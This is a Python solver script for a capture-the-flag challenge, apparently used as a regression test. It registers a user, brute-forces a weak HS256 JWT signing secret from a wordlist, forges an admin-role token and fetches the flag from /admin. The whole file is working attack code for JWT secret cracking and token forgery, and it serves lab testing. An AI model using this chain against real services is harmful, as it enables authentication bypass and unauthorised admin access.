#!/usr/bin/env python3
"""
E1 "Token of Trust" — automated solver (regression test).

Intended path, fully automated:
  1. register a normal user and lift the issued JWT (role:"user");
  2. crack the weak HS256 secret offline with a wordlist (jwt-cracker style);
  3. forge a token with role:"admin" signed by the cracked secret;
  4. read the flag from /admin.

Standard library only. Usage: python solve.py [base_url]   (default http://localhost:8080)
"""
import base64
import hashlib
import hmac
import json
import os
import re
import secrets
import sys
import urllib.parse
import urllib.request
from http.cookiejar import CookieJar

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://localhost:8080").rstrip("/")
WORDLIST = os.path.join(os.path.dirname(os.path.abspath(__file__)), "wordlist.txt")
FLAG_RE = re.compile(r"DataCity\{[0-9A-Za-z_]+\}")


def b64u_dec(s):
    return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))


def b64u_enc(b):
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


def register_and_get_token():
    """Register a throwaway user; return the JWT the app issues to us."""
    user = "solver_" + secrets.token_hex(4)
    data = urllib.parse.urlencode({"username": user, "password": "solverpass"}).encode()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(CookieJar()))
    with opener.open(urllib.request.Request(BASE + "/register", data=data), timeout=15) as r:
        html = r.read().decode("utf-8", "replace")
    m = re.search(r'id="tok">([^<]+)<', html)
    if not m:
        raise SystemExit("[!] could not obtain a session token from /register")
    return m.group(1).strip()


def crack_secret(token):
    """Recover the HS256 signing key by trying each wordlist entry."""
    header_b64, payload_b64, sig_b64 = token.split(".")
    signing_input = f"{header_b64}.{payload_b64}".encode()
    want = b64u_dec(sig_b64)
    with open(WORDLIST, "r", encoding="utf-8", errors="ignore") as f:
        for i, line in enumerate(f, 1):
            cand = line.rstrip("\n")
            if not cand:
                continue
            mac = hmac.new(cand.encode(), signing_input, hashlib.sha256).digest()
            if hmac.compare_digest(mac, want):
                return cand, i
    raise SystemExit("[!] secret not found in wordlist")


def forge_admin_token(secret):
    header = b64u_enc(json.dumps({"alg": "HS256", "typ": "JWT"}, separators=(",", ":")).encode())
    payload = b64u_enc(json.dumps({"sub": "solver", "role": "admin"}, separators=(",", ":")).encode())
    signing_input = f"{header}.{payload}".encode()
    sig = b64u_enc(hmac.new(secret.encode(), signing_input, hashlib.sha256).digest())
    return f"{header}.{payload}.{sig}"


def fetch_admin(token):
    req = urllib.request.Request(BASE + "/admin", headers={"Cookie": f"token={token}"})
    with urllib.request.urlopen(req, timeout=15) as r:
        return r.read().decode("utf-8", "replace")


def main():
    print(f"[*] target: {BASE}")
    token = register_and_get_token()
    print(f"[*] got user token: {token[:38]}...")

    payload = json.loads(b64u_dec(token.split(".")[1]))
    print(f"[*] our role is '{payload.get('role')}' — need 'admin'")

    secret, line = crack_secret(token)
    print(f"[+] cracked signing secret: '{secret}' (wordlist line {line})")

    forged = forge_admin_token(secret)
    print(f"[*] forged admin token: {forged[:38]}...")

    html = fetch_admin(forged)
    m = FLAG_RE.search(html)
    if not m:
        raise SystemExit("[!] /admin reached but no flag found")
    print(f"[+] FLAG: {m.group(0)}")


if __name__ == "__main__":
    main()
